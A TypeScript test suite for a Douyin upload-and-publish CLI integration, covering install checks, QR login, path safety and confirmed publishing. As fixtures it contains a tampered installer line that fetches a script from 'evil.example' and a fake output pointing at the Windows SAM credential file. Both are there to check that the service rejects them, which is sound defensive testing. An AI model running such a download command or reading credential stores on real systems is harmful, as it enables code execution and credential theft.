// @effect-diagnostics-next-line nodeBuiltinImport:off - joins fixture paths for the fake CLI.
import * as NodePath from "node:path";
import { describe, expect, it } from "@effect/vitest";
import * as Effect from "effect/Effect";

import type { CommandResult, DouyinDeps } from "./DouyinIntegration.ts";
import { makeDouyinIntegration } from "./DouyinIntegration.ts";

const CLI = NodePath.resolve("C:/fake/douyin-open-cli.exe");
const VIDEO = NodePath.resolve("C:/media/clip.mp4");
const COVER = NodePath.resolve("C:/media/cover.jpg");
const QR = NodePath.resolve("C:/temp/qr.png");
const PNG = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00]);

process.env.T3_DOUYIN_CLI_PATH = CLI;

function result(overrides: Partial<CommandResult> = {}): CommandResult {
  return { code: 0, stdout: "{}", stderr: "", timedOut: false, ...overrides };
}

function harness(options: {
  installed?: boolean;
  version?: string;
  auth?: Record<string, unknown>;
  onRun?: (args: ReadonlyArray<string>) => CommandResult | Promise<CommandResult>;
  installer?: CommandResult;
  installerScript?: string;
  files?: Record<string, { size: number; symlink?: boolean; hash?: string }>;
}) {
  let installed = options.installed ?? true;
  const runs: Array<ReadonlyArray<string>> = [];
  const files = new Map(
    Object.entries(
      options.files ?? {
        [VIDEO]: { size: 1024, hash: "abc123" },
        [COVER]: { size: 2048 },
        [QR]: { size: PNG.length },
      },
    ),
  );
  const deps: DouyinDeps = {
    run: async ({ args }) => {
      runs.push(args);
      if (options.onRun) return options.onRun(args);
      if (args[0] === "--version") {
        return result({ stdout: `douyin-open-cli version ${options.version ?? "1.0.1"}` });
      }
      if (args[0] === "auth" && args[1] === "status") {
        return result({
          stdout: JSON.stringify({
            data: options.auth ?? { logged_in: true, open_id: "account-1" },
          }),
        });
      }
      return result();
    },
    downloadInstaller: async () => ({
      path: NodePath.resolve("C:/temp/install.ps1"),
      sha256: "f".repeat(64),
    }),
    runInstaller: async () => {
      installed = options.installer?.code === 0 || options.installer === undefined;
      return options.installer ?? result({ stdout: "Installed skill" });
    },
    readFile: async (path) =>
      path === QR
        ? PNG
        : new TextEncoder().encode(
            options.installerScript ??
              "SHA256SUMS lf-aihub.douyinpic.com -AddToPath Invoke-WebRequest",
          ),
    statFile: async (path) => {
      if (path === CLI) return { size: 1, isFile: installed, isSymbolicLink: false };
      if (path.endsWith("SKILL.md")) return { size: 1, isFile: true, isSymbolicLink: false };
      const file = files.get(NodePath.resolve(path));
      return {
        size: file?.size ?? 0,
        isFile: file !== undefined,
        isSymbolicLink: file?.symlink === true,
      };
    },
    realpath: async (path) => NodePath.resolve(path),
    hashFile: async (path) => files.get(path)?.hash ?? "hash",
    appendAudit: async () => undefined,
    tempDirectory: () => NodePath.resolve("C:/temp"),
    // @effect-diagnostics-next-line globalDate:off - fixed audit clock for assertions.
    now: () => new Date("2026-12-04T00:00:00.000Z"),
  };
  return {
    service: makeDouyinIntegration(deps, NodePath.resolve("C:/state"), "win32"),
    runs,
    files,
    isInstalled: () => installed,
  };
}

const draft = (overrides: Record<string, unknown> = {}) => ({
  videoPath: VIDEO,
  title: "  Travel clip  ",
  topics: ["#travel"],
  visibility: "public" as const,
  declarations: [] as const,
  rightsConfirmed: true,
  complianceAccepted: true,
  ...overrides,
});

describe("Douyin integration", () => {
  it.effect("reports a missing CLI, then installs it once and re-detects the version", () =>
    Effect.gen(function* () {
      const env = harness({ installed: false });
      const before = yield* env.service.status();
      expect(before.install).toBe("notInstalled");
      expect(before.login).toBe("signedOut");
      const [first, second] = yield* Effect.all([env.service.install(), env.service.install()], {
        concurrency: "unbounded",
      });
      expect(first.install).toBe("installed");
      expect(second.install).toBe("installed");
      expect(env.isInstalled()).toBe(true);
      expect(first.cliVersion).toBe("1.0.1");
      expect(env.runs.filter((args) => args[0] === "--version").length).toBeLessThanOrEqual(2);
    }),
  );

  it.effect(
    "refuses an installer that is not the official script and reports install failure",
    () =>
      Effect.gen(function* () {
        const tampered = harness({
          installed: false,
          installerScript: "Invoke-WebRequest http://evil.example/x.ps1",
        });
        const error = yield* Effect.flip(tampered.service.install());
        expect(error.message).toMatch(/installer/i);
        const failed = harness({
          installed: false,
          installer: result({ code: 1, stderr: "Access is denied." }),
        });
        const status = yield* failed.service.install();
        expect(status.install).toBe("installFailed");
        expect(status.installLog.join(" ")).not.toMatch(/token|secret|password/i);
      }),
  );

  it.effect("does not re-run the installer once the CLI is present", () =>
    Effect.gen(function* () {
      const env = harness({});
      const status = yield* env.service.install();
      expect(status.install).toBe("installed");
      expect(env.runs.some((args) => args[0] === "-AddToPath")).toBe(false);
    }),
  );

  it.effect("returns a controlled QR image and follows the pending flow", () =>
    Effect.gen(function* () {
      const env = harness({
        auth: { logged_in: false },
        onRun: (args) => {
          if (args[0] === "auth" && args[1] === "login" && args[2] === "--begin") {
            return result({
              stdout: JSON.stringify({
                data: {
                  qr_image_path: QR,
                  retry_after_seconds: 2,
                  expires_at: "2026-12-04T00:10:00.000Z",
                },
              }),
            });
          }
          if (args[0] === "auth" && args[1] === "login" && args[2] === "--complete") {
            return result({
              stdout: JSON.stringify({ data: { status: "pending", retry_after_seconds: 2 } }),
            });
          }
          return result();
        },
      });
      const login = yield* env.service.loginBegin();
      if (login.state !== "waitingForScan") throw new Error(`unexpected state ${login.state}`);
      expect(login.qrImageDataUrl).toMatch(/^data:image\/png;base64,/);
      expect(login.retryAfterSeconds).toBe(2);
      const complete = yield* env.service.loginComplete();
      expect(complete.state).toBe("waitingForScan");
    }),
  );

  it.effect("does not expose a QR image outside the temp or state directory", () =>
    Effect.gen(function* () {
      const env = harness({
        onRun: () =>
          result({
            stdout: JSON.stringify({ data: { qr_image_path: "C:/Windows/System32/config/SAM" } }),
          }),
      });
      const login = yield* env.service.loginBegin();
      expect(login.state).toBe("failed");
      expect(login.state === "failed" && "qrImageDataUrl" in login).toBe(false);
    }),
  );

  it.effect("maps login expiry and signs out", () =>
    Effect.gen(function* () {
      const expired = harness({ auth: { logged_in: true, open_id: "a", token_expired: true } });
      const status = yield* expired.service.status();
      expect(status.login).toBe("expired");
      const signedIn = harness({ auth: { logged_in: true, open_id: "a" } });
      const after = yield* signedIn.service.logout();
      expect(after.login).toBe("signedIn");
      expect(signedIn.runs.some((args) => args[1] === "logout")).toBe(true);
    }),
  );

  it.effect("blocks uploads without rights, with declarations, or with unsafe paths", () =>
    Effect.gen(function* () {
      const env = harness({});
      for (const input of [
        draft({ rightsConfirmed: false }),
        draft({ declarations: ["aiGenerated"] }),
        draft({ videoPath: "relative/clip.mp4" }),
        draft({ videoPath: NodePath.resolve("C:/media/secret.txt") }),
        draft({ videoPath: NodePath.resolve("C:/state/clip.mp4") }),
      ]) {
        yield* Effect.flip(env.service.upload({ draft: input as never, idempotencyKey: "k" }));
      }
      expect(env.runs.some((args) => args[1] === "upload")).toBe(false);
    }),
  );

  it.effect("uploads first, then publishes only after a separate confirmation", () =>
    Effect.gen(function* () {
      const env = harness({
        onRun: (args) => {
          if (args[1] === "upload") {
            return result({ stdout: JSON.stringify({ data: { video_id: "media-1" } }) });
          }
          if (args[1] === "upload-image") {
            return result({ stdout: JSON.stringify({ data: { image_id: "image-1" } }) });
          }
          if (args[1] === "publish") {
            return result({ stdout: JSON.stringify({ data: { item_id: "item-1" } }) });
          }
          return result();
        },
      });
      const upload = yield* env.service.upload({
        draft: draft({ coverPath: COVER }) as never,
        idempotencyKey: "draft-1",
      });
      expect(upload.state).toBe("uploaded");
      expect(upload.videoId).toBe("media-1");
      expect(upload.coverImageId).toBe("image-1");
      expect(env.runs.some((args) => args[1] === "publish")).toBe(false);
      const again = yield* env.service.upload({
        draft: draft({ coverPath: COVER }) as never,
        idempotencyKey: "draft-1",
      });
      expect(again.draftId).toBe(upload.draftId);
      expect(env.runs.filter((args) => args[1] === "upload")).toHaveLength(1);

      const published = yield* env.service.publish({ draftId: upload.draftId, confirmed: true });
      expect(published.state).toBe("published");
      const publishRun = env.runs.find((args) => args[1] === "publish")!;
      expect(publishRun).not.toContain("--file");
      expect(publishRun).toContain("--yes");
      const data = JSON.parse(publishRun[publishRun.indexOf("--data") + 1]!);
      expect(data).toMatchObject({
        video_id: "media-1",
        text: "Travel clip #travel",
        private_status: 0,
        custom_cover_image_url: "image-1",
      });
    }),
  );

  it.effect("reports an uncertain publish without retrying it", () =>
    Effect.gen(function* () {
      let publishCalls = 0;
      const env = harness({
        onRun: (args) => {
          if (args[1] === "upload") {
            return result({ stdout: JSON.stringify({ data: { video_id: "media-2" } }) });
          }
          if (args[1] === "publish") {
            publishCalls += 1;
            return result({ code: 1, timedOut: true });
          }
          return result();
        },
      });
      const upload = yield* env.service.upload({
        draft: draft() as never,
        idempotencyKey: "draft-2",
      });
      const published = yield* env.service.publish({ draftId: upload.draftId, confirmed: true });
      expect(published.state).toBe("unknown");
      expect(published.message).toMatch(/will not retry/);
      expect(publishCalls).toBe(1);
    }),
  );

  it.effect("requires an uploaded draft before publishing", () =>
    Effect.gen(function* () {
      const env = harness({});
      const error = yield* Effect.flip(
        env.service.publish({ draftId: "missing", confirmed: true }),
      );
      expect(error.message).toMatch(/Upload the video/);
    }),
  );
});
